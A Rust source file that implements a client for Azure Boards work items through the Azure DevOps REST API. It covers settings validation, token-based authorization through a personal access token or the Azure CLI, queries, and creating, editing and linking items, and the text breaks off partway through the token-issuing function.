//! Azure Boards work items through the Azure DevOps REST API.

/// The Azure DevOps Server collections a user approved to receive their Azure credential.
pub mod servers;

use std::{
    collections::{BTreeMap, BTreeSet},
    fmt, io,
    process::{Command, Stdio},
    sync::{Mutex, PoisonError},
    time::{Duration, Instant},
};

use base64::{Engine, engine::general_purpose::STANDARD};
use chrono::{DateTime, SecondsFormat, Utc};
use json_patch::{
    AddOperation, Patch, PatchOperation, ReplaceOperation, TestOperation, jsonptr::PointerBuf,
};
use serde::{Deserialize, Serialize, de::DeserializeOwned};
use thiserror::Error;
use ureq::{
    Agent, Timeout,
    config::Config,
    http::{self, Method, StatusCode},
    tls::{RootCerts, TlsConfig},
};
use url::Url;

use self::servers::Server;
use crate::{
    command::ChildExt,
    domain::{
        item::{
            Created, Destination, FieldName, Item, Kind, Mark, Placement, PriorityPlace, Revision,
            Saved,
            ports::{
                Cause, CheckError, EditError, FindError, LinkError, ListError, Listed, MarkedError,
                NotCreated, ReadError as ItemReadError, SendError, Tracker,
            },
        },
        part::Parts,
        priority::Priority,
        tracker::{self, Collection, CollectionError, Provider, Reference, Selection},
    },
    excerpt::StrExt,
};

/// How errors name this tracker.
const TRACKER: &str = "Azure Boards";
const API_VERSION: &str = "api-version=7.1";
/// The longest `System.Title` Azure Boards accepts.
const TITLE_LIMIT: usize = 255;
/// The Microsoft Entra resource that identifies Azure DevOps.
const RESOURCE: &str = "499b84ac-1321-427f-aa17-267ca6975798";
const CHILD_TO_PARENT: &str = "System.LinkTypes.Hierarchy-Reverse";
/// The field that holds a work item's priority, 1 to 4 in every process.
const PRIORITY: &str = "Microsoft.VSTS.Common.Priority";
/// The fields TJ reads back from a work item.
const READ_FIELDS: &str = "System.TeamProject,System.Title,System.WorkItemType,System.State,System.Tags,System.Description,Microsoft.VSTS.Common.Priority";
const PATCH: &str = "application/json-patch+json";
const JSON: &str = "application/json";
/// Azure DevOps reads at most this many ids in one work item request.
const BATCH: usize = 200;
/// Longest the Azure CLI may take to issue a token.
const TOKEN_TIMEOUT: Duration = Duration::from_secs(30);
/// Longest TJ reuses a token the Azure CLI issued. The CLI renews a token with five minutes or
/// less left, so one it issued lasts at least this long, however long TJ waits between requests,
/// such as a review's passes between its check and its filing.
const TOKEN_REUSE: Duration = Duration::from_mins(4);

/// A field the destination requires, with the values it accepts.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Field {
    /// The name callers supply, such as `attribution`.
    name: FieldName,
    /// The work item field it sets, such as `Custom.Attribution`.
    path: String,
    /// The accepted values; empty accepts any non-empty value.
    values: Vec<String>,
}

/// A declared field names no work item field.
#[derive(Debug, Error, PartialEq, Eq)]
#[error("field `{}` needs a `field` reference name", .0.as_str())]
pub struct PathError(FieldName);

impl Field {
    /// The field `name` callers supply, setting the work item field `path` to one of `values`, or
    /// to any non-empty value when `values` is empty.
    pub fn new(name: FieldName, path: String, values: Vec<String>) -> Result<Self, PathError> {
        if path.trim().is_empty() {
            return Err(PathError(name));
        }
        Ok(Self { name, path, values })
    }

    fn accepts(&self, value: &str) -> bool {
        !value.trim().is_empty()
            && (self.values.is_empty() || self.values.iter().any(|v| v == value))
    }

    fn usage(&self) -> String {
        let accepted = if self.values.is_empty() {
            "value".to_owned()
        } else {
            self.values.join("|")
        };
        format!("{}=<{accepted}>", self.name.as_str())
    }
}

/// Where work items go: an organization's project, and the area they are filed under.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Place {
    /// The organization.
    pub organization: String,
    /// The project in it.
    pub project: String,
    /// The area path, the project's default when unset.
    pub area_path: Option<String>,
    /// The organization's base URL, `https://dev.azure.com/{organization}` when unset.
    pub url: Option<String>,
}

/// Where and what to create.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Settings {
    organization: String,
    project: String,
    /// The work item type of each kind of work item, since each process names its own.
    types: BTreeMap<Kind, String>,
    priority: PriorityPlace,
    area_path: Option<String>,
    fields: Vec<Field>,
    /// The organization's base address.
    collection: Collection,
    /// The tracker scope its work items are referenced in.
    selection: Selection,
}

impl Settings {
    /// Work items at `place`, each kind created as the type `types` maps it to, keeping its
    /// priority in `priority` and carrying `fields`.
    pub fn new(
        place: Place,
        types: BTreeMap<Kind, String>,
        priority: PriorityPlace,
        fields: Vec<Field>,
    ) -> Result<Self, SettingsError> {
        let Place {
            organization,
            project,
            area_path,
            url,
        } = place;
        for (name, value) in [("organization", &organization), ("project", &project)] {
            if value.trim().is_empty() {
                return Err(SettingsError::Empty(name));
            }
        }
        // A work item names its project by name, so TJ can tell whether an item is the
        // project's only from its name.
        if uuid::Uuid::parse_str(project.trim()).is_ok() {
            return Err(SettingsError::ProjectId(project));
        }
        if types.is_empty() {
            return Err(SettingsError::NoTypes);
        }
        if types.values().any(|name| name.trim().is_empty()) {
            return Err(SettingsError::Empty("work item type"));
        }
        // A type two kinds share would read back as either, so TJ couldn't tell which it is.
        let mut seen = BTreeSet::new();
        if let Some(shared) = types
            .values()
            .find(|name| !seen.insert(name.trim().to_lowercase()))
        {
            return Err(SettingsError::SharedType(shared.clone()));
        }
        let cloud = Selection::new(
            Provider::AZURE_DEVOPS,
            &format!("dev.azure.com/{organization}"),
        )
        .map_err(|source| SettingsError::Organization {
            organization: organization.clone(),
            source,
        })?;
        let collection = match url {
            Some(url) => Collection::parse(&url).map_err(SettingsError::Url)?,
            None => Collection::parse(&format!("https://dev.azure.com/{organization}"))
                .map_err(SettingsError::Url)?,
        };
        let selection = if collection.is_cloud(&organization) {
            cloud
        } else {
            Selection::new(Provider::AZURE_DEVOPS, collection.url().as_str())
                .expect("a collection's URL is an Azure DevOps scope")
        };
        Ok(Self {
            organization,
            project,
            types,
            priority,
            area_path: area_path.filter(|path| !path.trim().is_empty()),
            fields,
            collection,
            selection,
        })
    }

    /// The tracker scope its work items are referenced in.
    pub fn selection(&self) -> &Selection {
        &self.selection
    }

    /// The organization's base address. A server other than Azure DevOps Services must be
    /// `approved`, which is read only then.
    fn collection(
        &self,
        approved: impl FnOnce() -> Result<Vec<Server>, servers::ReadError>,
    ) -> Result<Collection, ServerError> {
        let collection = self.collection.clone();
        if collection.is_cloud(&self.organization) {
            return Ok(collection);
        }
        let server = Server::new(collection).map_err(ServerError::Unapprovable)?;
        if approved()
            .map_err(ServerError::Approvals)?
            .contains(&server)
        {
            Ok(server.into_collection())
        } else {
            Err(ServerError::Unapproved(server))
        }
    }
}

/// How requests are authorized.
#[derive(Clone, PartialEq, Eq, Hash)]
pub enum Credential {
    /// A personal access token, from `AZURE_DEVOPS_EXT_PAT`.
    Pat(String),
    /// A token the Azure CLI issues for the signed-in user.
    AzureCli,
}

impl fmt::Debug for Credential {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Pat(_) => f.write_str("Pat(..)"),
            Self::AzureCli => f.write_str("AzureCli"),
        }
    }
}

/// The settings do not describe a destination.
#[derive(Debug, Error)]
pub enum SettingsError {
    /// A required setting is empty.
    #[error("the Azure DevOps {0} must not be empty")]
    Empty(&'static str),
    /// No kind of work item is mapped to a type.
    #[error(
        "an Azure Boards tracker needs a types table naming the work item type for each kind: [trackers.NAME.types] with Bug = \"...\", Task = \"...\" and Feature = \"...\""
    )]
    NoTypes,
    /// The project is given by its ID, not its name.
    #[error(
        "the Azure DevOps project `{0}` is an ID: give the project's name, which each work item names"
    )]
    ProjectId(String),
    /// Two kinds are mapped to one work item type.
    #[error(
        "the types table maps two kinds to the work item type `{0}`: give each kind its own type, since TJ tells a work item's kind by its type"
    )]
    SharedType(String),
    /// The organization cannot scope work item references.
    #[error("`{organization}` is not a valid Azure DevOps organization")]
    Organization {
        /// The rejected organization.
        organization: String,
        /// Why it cannot scope references.
        #[source]
        source: tracker::SelectionError,
    },
    /// The URL is not an organization's base address.
    #[error("the Azure DevOps URL is not an organization's base address")]
    Url(#[source] CollectionError),
}

/// The project's server cannot receive the Azure credential.
#[derive(Debug, Error)]
pub enum ServerError {
    /// The project selects a server the user has not approved to receive their credential.
    #[error(
        "{0} is not an approved Azure DevOps server; if you trust it with your Azure credential, run `tj item allow \"{0}\"` once"
    )]
    Unapproved(Server),
    /// The project selects a server no approval may name, such as one reached over plain http.
    #[error("the project's Azure DevOps server cannot be approved")]
    Unapprovable(#[source] servers::Unapprovable),
    /// The approved servers could not be read.
    #[error(transparent)]
    Approvals(servers::ReadError),
}

/// Azure Boards work items in one project, each kind created as the type its settings map it
/// to.
pub struct Boards {
    destination: Destination,
    base: Url,
    project: String,
    types: BTreeMap<Kind, String>,
    priority: PriorityPlace,
    area_path: Option<String>,
    fields: Vec<Field>,
    credential: Credential,
    /// The Azure CLI's last token.
    token: Mutex<Option<Token>>,
    agent: Agent,
}

impl fmt::Debug for Boards {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Boards")
            .field("destination", &self.destination)
            .field("base", &self.base.as_str())
            .finish_non_exhaustive()
    }
}

impl Boards {
    /// Prepare the client. A server other than Azure DevOps Services must be `approved`, which is
    /// read only then.
    pub fn new(
        settings: Settings,
        credential: Credential,
        approved: impl FnOnce() -> Result<Vec<Server>, servers::ReadError>,
    ) -> Result<Self, ServerError> {
        let base = settings.collection(approved)?.url().clone();
        let Settings {
            project,
            types,
            priority,
            area_path,
            fields,
            selection,
            ..
        } = settings;
        let loopback = base.scheme() == "http";
        let mut config = Config::builder()
            .tls_config(
                TlsConfig::builder()
                    .root_certs(RootCerts::PlatformVerifier)
                    .build(),
            )
            .timeout_global(Some(Duration::from_mins(1)))
            .http_status_as_error(false)
            .max_redirects(0)
            .max_redirects_will_error(false);
        if loopback {
            config = config.proxy(None);
        }
        Ok(Self {
            destination: Destination::new(selection, &project),
            base,
            project,
            types,
            priority,
            area_path,
            fields,
            credential,
            token: Mutex::new(None),
            agent: Agent::new_with_config(config.build()),
        })
    }

    fn reference(&self, id: u64) -> Result<Reference, tracker::ReferenceError> {
        Reference::new(
            Provider::AZURE_DEVOPS,
            self.destination.tracker().scope().as_str(),
            &id.to_string(),
        )
    }

    /// The states of `work_item_type` in which a work item is finished: those in the
    /// `Completed` or `Removed` category, whatever a custom process names them.
    fn closed_states(&self, work_item_type: &str) -> Result<Vec<String>, ReadError> {
        let url = self.endpoint(
            true,
            &["_apis", "wit", "workitemtypes", work_item_type, "states"],
            API_VERSION,
        );
        let reply = self.get(&url).map_err(ReadError::Exchange)?;
        Ok(reply
            .read::<States>()
            .map_err(ReadError::Reply)?
            .value
            .into_iter()
            .filter(|state| matches!(state.category.as_str(), "Completed" | "Removed"))
            .map(|state| state.name)
            .collect())
    }

    /// Each work item type TJ creates, with its closed states, which may be open states of
    /// another type.
    fn types_with_closed_states(&self) -> Result<Vec<(String, BTreeSet<String>)>, ReadError> {
        self.types
            .values()
            .map(|name| {
                Ok((
                    name.clone(),
                    self.closed_states(name)?.into_iter().collect(),
                ))
            })
            .collect()
    }

    /// The work items `ids` names, at most [`BATCH`] of them, with their titles.
    fn titled(&self, ids: &[u64]) -> Result<Vec<Work>, ReadError> {
        let list: Vec<String> = ids.iter().map(ToString::to_string).collect();
        let url = self.endpoint(
            false,
            &["_apis", "wit", "workitems"],
            &format!("ids={}&fields=System.Title&{API_VERSION}", list.join(",")),
        );
        let reply = self.get(&url).map_err(ReadError::Exchange)?;
        Ok(reply.read::<Fetched>().map_err(ReadError::Reply)?.value)
    }

    /// The ids of the work items `wiql` selects, posted to `url`.
    fn query(&self, url: &Url, wiql: &Wiql) -> Result<Vec<u64>, ReadError> {
        let reply = self
            .call(Method::POST, url, Some((JSON, wiql)))
            .map_err(ReadError::Exchange)?;
        Ok(reply
            .read::<WorkItemQueryResult>()
            .map_err(ReadError::Reply)?
            .work_items
            .into_iter()
            .map(|entry| entry.id)
            .collect())
    }

    /// `{base}[/{project}]/{tail}?{query}`, with each segment percent-encoded.
    fn endpoint(&self, project: bool, tail: &[&str], query: &str) -> Url {
        let mut url = self.base.clone();
        {
            let mut path = url
                .path_segments_mut()
                .expect("the base URL was checked to be hierarchical");
            path.pop_if_empty();
            if project {
                path.push(&self.project);
            }
            path.extend(tail);
        }
        if !query.is_empty() {
            url.set_query(Some(query));
        }
        url
    }

    /// The address a person opens the item at.
    fn page(&self, id: u64) -> String {
        self.endpoint(true, &["_workitems", "edit", &id.to_string()], "")
            .into()
    }

    fn item(&self, id: u64, links: Option<&Links>) -> Result<Created, Unusable> {
        let url = links
            .and_then(|links| links.html.as_ref())
            .map_or_else(|| self.page(id), |link| link.href.clone());
        Ok(Created::new(
            self.reference(id).map_err(Unusable)?,
            Some(url),
        ))
    }

    /// Existing parent links must name the same collection as the new item's reference.
    fn points_at(&self, href: &str, id: &str) -> bool {
        let Ok(mut url) = Url::parse(href) else {
            return false;
        };
        let Some((collection_path, resource)) =
            url.path().trim_end_matches('/').rsplit_once("/_apis/")
        else {
            return false;
        };
        let Some((resource, found)) = resource.rsplit_once('/') else {
            return false;
        };
        if found != id || !resource.eq_ignore_ascii_case("wit/workitems") {
            return false;
        }
        let collection_path = collection_path.to_owned();
        url.set_query(None);
        url.set_fragment(None);
        // Azure may include a project after the collection in an API resource URL.
        for path in [
            Some(collection_path.as_str()),
            collection_path.rsplit_once('/').map(|(base, _)| base),
        ]
        .into_iter()
        .flatten()
        {
            url.set_path(path);
            if let Ok(candidate) = Collection::parse(url.as_str())
                && (candidate.url() == &self.base
                    || self
                        .destination
                        .tracker()
                        .scope()
                        .as_str()
                        .strip_prefix("dev.azure.com/")
                        .is_some_and(|organization| candidate.is_cloud(organization)))
            {
                return true;
            }
        }
        false
    }

    fn authorization(&self) -> Result<String, CliError> {
        match &self.credential {
            Credential::Pat(pat) => Ok(format!("Basic {}", STANDARD.encode(format!(":{pat}")))),
            Credential::AzureCli => {
                let mut cached = self.token.lock().unwrap_or_else(PoisonError::into_inner);
                let token = match cached
                    .take()
                    .filter(|token| token.is_reusable(Instant::now()))
                {
                    Some(token) => token,
                    None => Token::issue()?,
                };
                Ok(format!("Bearer {}", cached.insert(token).as_str()))
            }
        }
    }

    fn call<T: Serialize>(
        &self,
        method: Method,
        url: &Url,
        body: Option<(&str, &T)>,
    ) -> Result<Reply, Failure> {
        let authorization = self.authorization().map_err(Failure::Credential)?;
        let request = http::Request::builder()
            .method(method)
            .uri(url.as_str())
            .header("Authorization", authorization)
            .header("Accept", JSON);
        let response = match body {
            Some((content_type, body)) => self.agent.run(
                request
                    .header("Content-Type", content_type)
                    .body(serde_json::to_string(body).expect("a request body serializes"))
                    .map_err(Failure::Build)?,
            ),
            None => self.agent.run(request.body(()).map_err(Failure::Build)?),
        }
        .map_err(Failure::from_transport)?;
        let mut reply = Reply {
            status: response.status(),
            body: String::new(),
            location: response
                .headers()
                .get("location")
                .and_then(|value| value.to_str().ok())
                .map(str::to_owned),
        };
        match response.into_body().read_to_string() {
            Ok(text) => reply.body = text,
            Err(error) if reply.succeeded() => return Err(Failure::Body(error)),
            Err(_) => {}
        }
        Ok(reply)
    }

    fn get(&self, url: &Url) -> Result<Reply, Failure> {
        self.call::<()>(Method::GET, url, None)
    }

    /// The type `kind` is created as, or the check's refusal naming the kinds this project maps.
    fn work_item_type(&self, kind: Kind) -> Result<&str, CheckError> {
        self.types
            .get(&kind)
            .map(String::as_str)
            .ok_or_else(|| CheckError::Kind {
                tracker: TRACKER,
                kind,
                offered: self
                    .types
                    .keys()
                    .map(|kind| kind.as_str().to_owned())
                    .collect(),
            })
    }

    /// The tags `item` carries here: its marks, and its priority where work items keep it as a
    /// tag.
    fn tags(&self, item: &Item) -> Vec<String> {
        let mut marks = item.marks();
        if self.priority.is_label() {
            marks.push(Mark::Priority(item.priority()));
        }
        marks.iter().map(ToString::to_string).collect()
    }

    /// The operations that write each of `item`'s fields TJ owns but its tags.
    fn fields(&self, item: &Item) -> Vec<PatchOperation> {
        let mut operations = vec![
            set("System.Title", item.title().as_str().into()),
            set("System.Description", item.description().render().into()),
            // Azure Boards stores the description as Markdown, not HTML, so it reads back as
            // it was written.
            PatchOperation::Add(AddOperation {
                path: PointerBuf::from_tokens(["multilineFieldsFormat", "System.Description"]),
                value: "Markdown".into(),
            }),
        ];
        if self.priority == PriorityPlace::Field {
            operations.push(set(PRIORITY, item.priority().number().into()));
        }
        operations
    }

    /// The `System.Tags` value that carries `item`'s tags after the `kept` ones.
    fn tag_list(&self, item: &Item, kept: Vec<String>) -> serde_json::Value {
        let mut tags = kept;
        tags.extend(self.tags(item));
        tags.join("; ").into()
    }

    /// The JSON Patch that creates the item: every field TJ owns, and the caller- and
    /// project-supplied ones.
    fn creation(&self, item: &Item, placement: &Placement) -> Patch {
        let mut operations = self.fields(item);
        operations.push(set("System.Tags", self.tag_list(item, Vec::new())));
        if let Some(area) = &self.area_path {
            operations.push(set("System.AreaPath", area.as_str().into()));
        }
        for field in &self.fields {
            if let Some(value) = placement.fields().get(&field.name) {
                operations.push(set(&field.path, value.as_str().into()));
            }
        }
        Patch(operations)
    }

    /// Whether `project`, as a work item names it, is this tracker's project: project names
    /// match in any case.
    fn holds(&self, project: &str) -> bool {
        project.to_lowercase() == self.project.trim().to_lowercase()
    }

    /// The work item `id`'s fields TJ reads.
    fn fetch(&self, id: &str) -> Result<Reply, Failure> {
        let url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", id],
            &format!("fields={READ_FIELDS}&{API_VERSION}"),
        );
        self.get(&url)
    }

    /// The work items `select` selects, given each of the tracker's types with its closed states,
    /// or none when there is nothing to ask for.
    fn listed(
        &self,
        select: impl Fn(&[(String, BTreeSet<String>)]) -> Option<Wiql>,
    ) -> Result<Vec<Listed>, ListError> {
        let failed = |source| ListError {
            tracker: TRACKER,
            source,
        };
        let types = self
            .types_with_closed_states()
            .map_err(|error| failed(error.into()))?;
        let Some(wiql) = select(&types) else {
            return Ok(Vec::new());
        };
        let url = self.endpoint(
            true,
            &["_apis", "wit", "wiql"],
            &format!("{API_VERSION}&timePrecision=true"),
        );
        let ids = self
            .query(&url, &wiql)
            .map_err(|error| failed(error.into()))?;
        let mut listed = Vec::new();
        for chunk in ids.chunks(BATCH) {
            for work in self.titled(chunk).map_err(|error| failed(error.into()))? {
                listed.push(Listed {
                    item: self
                        .item(work.id, work.links.as_ref())
                        .map_err(|error| failed(error.into()))?,
                    title: work
                        .fields
                        .and_then(|fields| fields.title)
                        .unwrap_or_default(),
                });
            }
        }
        Ok(listed)
    }
}

/// An operation that sets `field` to `value`.
fn set(field: &str, value: serde_json::Value) -> PatchOperation {
    PatchOperation::Add(AddOperation {
        path: PointerBuf::from_tokens(["fields", field]),
        value,
    })
}

impl Tracker for Boards {
    fn destination(&self) -> &Destination {
        &self.destination
    }

    fn check(&self, item: &Item, placement: &Placement) -> Result<(), CheckError> {
        let names: Vec<String> = placement
            .fields()
            .keys()
            .filter(|name| self.fields.iter().all(|field| field.name != **name))
            .map(|name| name.as_str().to_owned())
            .collect();
        if !names.is_empty() {
            return Err(CheckError::Undeclared {
                tracker: TRACKER,
                names,
            });
        }
        let usage: Vec<String> = self
            .fields
            .iter()
            .filter(|field| {
                placement
                    .fields()
                    .get(&field.name)
                    .is_none_or(|value| !field.accepts(value))
            })
            .map(Field::usage)
            .collect();
        if !usage.is_empty() {
            return Err(CheckError::Missing {
                tracker: TRACKER,
                usage,
            });
        }
        if item.title().as_str().chars().count() > TITLE_LIMIT {
            return Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: TITLE_LIMIT,
            });
        }
        self.work_item_type(item.kind())?;
        let refused = |parent: &Reference| CheckError::Parent {
            tracker: TRACKER,
            parent: parent.clone(),
        };
        if let Some(parent) = placement.parent()
            && !self.destination.tracker().contains(parent)
        {
            return Err(refused(parent));
        }
        // The credential is obtained before anything is recorded, so a slow or signed-out Azure
        // CLI never holds the item lock or delays an attempt.
        self.authorization()
            .map_err(|error| CheckError::Credential {
                tracker: TRACKER,
                source: error.into(),
            })?;
        let Some(parent) = placement.parent() else {
            return Ok(());
        };
        // A mistyped parent would otherwise surface only after the work item exists.
        let url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", parent.native_id().as_str()],
            &format!("fields=System.Id&{API_VERSION}"),
        );
        let unconfirmed = |source| CheckError::Unconfirmed {
            tracker: TRACKER,
            source,
        };
        let reply = self.get(&url).map_err(|error| unconfirmed(error.into()))?;
        if reply.succeeded() {
            Ok(())
        } else if reply.status == StatusCode::NOT_FOUND {
            Err(refused(parent))
        } else {
            Err(unconfirmed(reply.rejection().into()))
        }
    }

    fn create(&self, item: &Item, placement: &Placement) -> Result<Created, SendError> {
        let work_item_type = self.work_item_type(item.kind()).map_err(|error| {
            SendError::NotCreated(NotCreated::Refused {
                tracker: TRACKER,
                source: error.into(),
            })
        })?;
        let url = self.endpoint(
            true,
            &["_apis", "wit", "workitems", &format!("${work_item_type}")],
            API_VERSION,
        );
        let reply = self
            .call(
                Method::POST,
                &url,
                Some((PATCH, &self.creation(item, placement))),
            )
            .map_err(Failure::into_send)?;
        if reply.status != StatusCode::OK {
            return Err(reply.rejection().into_send());
        }
        // The work item exists, but this reply does not say which it is.
        let lost = |source| SendError::Unknown {
            tracker: TRACKER,
            source,
        };
        let made: Made = reply.json().map_err(|error| lost(error.into()))?;
        self.item(made.id, made.links.as_ref())
            .map_err(|error| lost(error.into()))
    }

    fn find(&self, item: &Item, since: DateTime<Utc>) -> Result<Vec<Created>, FindError> {
        let failed = |source| FindError {
            tracker: TRACKER,
            source,
        };
        let url = self.endpoint(
            true,
            &["_apis", "wit", "wiql"],
            &format!("{API_VERSION}&timePrecision=true"),
        );
        let wiql = Wiql::created(self.types.values(), item.title().as_str(), since);
        let ids = self
            .query(&url, &wiql)
            .map_err(|error| failed(error.into()))?;
        let mut found = Vec::new();
        for chunk in ids.chunks(BATCH) {
            for work in self.titled(chunk).map_err(|error| failed(error.into()))? {
                let same = work
                    .fields
                    .as_ref()
                    .and_then(|fields| fields.title.as_deref())
                    == Some(item.title().as_str());
                if same {
                    found.push(
                        self.item(work.id, work.links.as_ref())
                            .map_err(|error| failed(error.into()))?,
                    );
                }
            }
        }
        Ok(found)
    }

    fn open_marked(&self, marker: &str) -> Result<Vec<Created>, MarkedError> {
        let failed = |source| MarkedError {
            tracker: TRACKER,
            source,
        };
        let types = self
            .types_with_closed_states()
            .map_err(|error| failed(error.into()))?;
        let url = self.endpoint(true, &["_apis", "wit", "wiql"], API_VERSION);
        let ids = self
            .query(&url, &Wiql::marked(&types, marker))
            .map_err(|error| failed(error.into()))?;
        ids.iter()
            .map(|&id| self.item(id, None).map_err(|error| failed(error.into())))
            .collect()
    }

    fn open(&self) -> Result<Vec<Listed>, ListError> {
        self.listed(|types| Some(Wiql::open(types)))
    }

    fn closed_since(&self, since: DateTime<Utc>) -> Result<Vec<Listed>, ListError> {
        self.listed(|types| Wiql::closed(types, since))
    }

    fn read(&self, item: &Reference) -> Result<Saved, ItemReadError> {
        let unreachable = |source: Cause| ItemReadError::Unreachable {
            tracker: TRACKER,
            item: item.clone(),
            source,
        };
        let not_found = || ItemReadError::NotFound {
            tracker: TRACKER,
            item: item.clone(),
        };
        let id = item.native_id().as_str();
        if !self.destination.tracker().contains(item) {
            return Err(not_found());
        }
        let reply = self.fetch(id).map_err(|error| unreachable(error.into()))?;
        if reply.status == StatusCode::NOT_FOUND {
            return Err(not_found());
        }
        if matches!(reply.status.as_u16(), 203 | 401 | 403) {
            return Err(ItemReadError::Denied {
                tracker: TRACKER,
                item: item.clone(),
                source: reply.rejection().into(),
            });
        }
        let read: ReadBack = reply.read().map_err(|error| unreachable(error.into()))?;
        // IDs are unique across the organization, so an ID from another project reads too.
        if !self.holds(&read.fields.project) {
            return Err(not_found());
        }
        let closed = self
            .closed_states(&read.fields.work_item_type)
            .map_err(|error| unreachable(error.into()))?;
        let created = self
            .item(read.id, None)
            .map_err(|error| unreachable(error.into()))?;
        Ok(read.saved(created, &closed, &self.types, self.priority))
    }

    fn edit(
        &self,
        item: &Reference,
        to: &Item,
        parts: &Parts,
        read: Option<Revision>,
    ) -> Result<(), EditError> {
        let failed = |source: Cause| EditError {
            tracker: TRACKER,
            item: item.clone(),
            source,
        };
        if !self.destination.tracker().contains(item) {
            return Err(failed(Conflict::Outside.into()));
        }
        let work_item_type = self
            .work_item_type(to.kind())
            .map_err(|error| failed(error.into()))?;
        let id = item.native_id().as_str();
        let reply = self.fetch(id).map_err(|error| failed(error.into()))?;
        let current: ReadBack = reply.read().map_err(|error| failed(error.into()))?;
        // IDs are unique across the organization, so an ID from another project reads too.
        if !self.holds(&current.fields.project) {
            return Err(failed(
                Conflict::Project(current.fields.project.clone()).into(),
            ));
        }
        // The test makes Azure DevOps refuse the patch if someone changed the item since TJ
        // read what it composed `to` from, rather than overwrite their change.
        let read = read.map_or(current.rev, Revision::number);
        let mut operations = vec![PatchOperation::Test(TestOperation {
            path: PointerBuf::from_tokens(["rev"]),
            value: read.into(),
        })];
        operations.extend(self.fields(to));
        // Keep every tag TJ doesn't write, and replace those it does. Azure DevOps adds the
        // tags of an `add` to those the item has, so only `replace` removes any.
        let had: Vec<String> = tags(current.fields.tags.as_deref()).collect();
        let tagged = !had.is_empty();
        let kept: Vec<String> = had
            .into_iter()
            .filter(|tag| !Mark::claims(tag, self.priority.is_label(), parts))
            .collect();
        let list = self.tag_list(to, kept);
        operations.push(if tagged {
            PatchOperation::Replace(ReplaceOperation {
                path: PointerBuf::from_tokens(["fields", "System.Tags"]),
                value: list,
            })
        } else {
            set("System.Tags", list)
        });
        // An unchanged mapped type isn't sent again. An unmapped one never reaches here
        // unasked: it reads as none of TJ's kinds, so an edit needs `--type`.
        if !current
            .fields
            .work_item_type
            .eq_ignore_ascii_case(work_item_type)
        {
            operations.push(set("System.WorkItemType", work_item_type.into()));
        }
        let url = self.endpoint(false, &["_apis", "wit", "workitems", id], API_VERSION);
        let reply = self
            .call(Method::PATCH, &url, Some((PATCH, &Patch(operations))))
            .map_err(|error| failed(error.into()))?;
        if reply.succeeded() {
            Ok(())
        } else {
            Err(failed(reply.rejection().into()))
        }
    }

    fn link_parent(&self, item: &Reference, parent: &Reference) -> Result<(), LinkError> {
        let failed = |source| LinkError {
            tracker: TRACKER,
            source,
        };
        let selection = self.destination.tracker();
        if !selection.contains(item) || !selection.contains(parent) {
            return Err(failed(Conflict::Outside.into()));
        }
        let id = item.native_id().as_str();
        let item_url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", id],
            &format!("$expand=relations&{API_VERSION}"),
        );
        let reply = self.get(&item_url).map_err(|error| failed(error.into()))?;
        let current: Linked = reply.read().map_err(|error| failed(error.into()))?;
        let parents: Vec<&Relation> = current
            .relations
            .iter()
            .flatten()
            .filter(|relation| relation.rel == CHILD_TO_PARENT)
            .collect();
        let wanted = parent.native_id().as_str();
        if parents
            .iter()
            .any(|relation| self.points_at(&relation.url, wanted))
        {
            return Ok(());
        }
        if !parents.is_empty() {
            return Err(failed(Conflict::Reparent.into()));
        }
        let relation = Relation {
            rel: CHILD_TO_PARENT.to_owned(),
            url: format!(
                "{}/_apis/wit/workItems/{wanted}",
                self.base.as_str().trim_end_matches('/')
            ),
        };
        // The test makes Azure DevOps refuse the patch if the item changed since it was read.
        let patch = Patch(vec![
            PatchOperation::Test(TestOperation {
                path: PointerBuf::from_tokens(["rev"]),
                value: current.rev.into(),
            }),
            PatchOperation::Add(AddOperation {
                path: PointerBuf::from_tokens(["relations", "-"]),
                value: serde_json::to_value(relation).expect("a relation serializes"),
            }),
        ]);
        let url = self.endpoint(false, &["_apis", "wit", "workitems", id], API_VERSION);
        let reply = self
            .call(Method::PATCH, &url, Some((PATCH, &patch)))
            .map_err(|error| failed(error.into()))?;
        if reply.succeeded() {
            Ok(())
        } else {
            Err(failed(reply.rejection().into()))
        }
    }
}

/// The tags in `text`, as Azure Boards joins them with `;`.
fn tags(text: Option<&str>) -> impl Iterator<Item = String> + '_ {
    text.unwrap_or_default()
        .split(';')
        .map(str::trim)
        .filter(|tag| !tag.is_empty())
        .map(str::to_owned)
}

/// The Azure CLI could not issue a token.
#[derive(Debug, Error)]
enum CliError {
    /// Neither `az` nor `az.cmd` is installed.
    #[error("neither AZURE_DEVOPS_EXT_PAT nor the Azure CLI (`az`) is available")]
    Missing,
    /// The CLI could not be started or waited for.
    #[error("could not run the Azure CLI")]
    Run(#[source] io::Error),
    /// The CLI did not finish in time and was stopped.
    #[error("the Azure CLI issued no token within {} seconds", TOKEN_TIMEOUT.as_secs())]
    Late,
    /// The CLI failed, such as when no one is signed in.
    #[error("the Azure CLI could not issue a token: {0}")]
    Refused(String),
    /// The CLI succeeded without printing a token.
    #[error("the Azure CLI returned no token")]
    Empty,
}

/// A bearer token the Azure CLI issued for the signed-in user. It is a secret, so its `Debug`
/// output omits it.
#[derive(Clone, PartialEq, Eq, Hash)]
struct Token {
    secret: String,
    issued: Instant,
}

impl fmt::Debug for Token {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("Token(..)")
    }
}

impl Token {
    /// Whether the token may be sent again at `now`.
    fn is_reusable(&self, now: Instant) -> bool {
        now.duration_since(self.issued) < TOKEN_REUSE
    }

    /// Ask the Azure CLI for a token. It is read from the CLI's output, never passed on a command
    /// line, and the CLI is stopped after [`TOKEN_TIMEOUT`].
    fn issue() -> Result<Self, CliError> {
        for program in ["az", "az.cmd"] {
            // std runs `az.cmd` through cmd.exe with Windows' batch-file quoting rules.
            let mut child = match Command::new(program)
                .args([
                    "account",
                    "get-access-token",
                    "--resource",
                    RESOURCE,
                    "--query",
                    "accessToken",
                    "-o",
                    "tsv",
                ])
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
            {
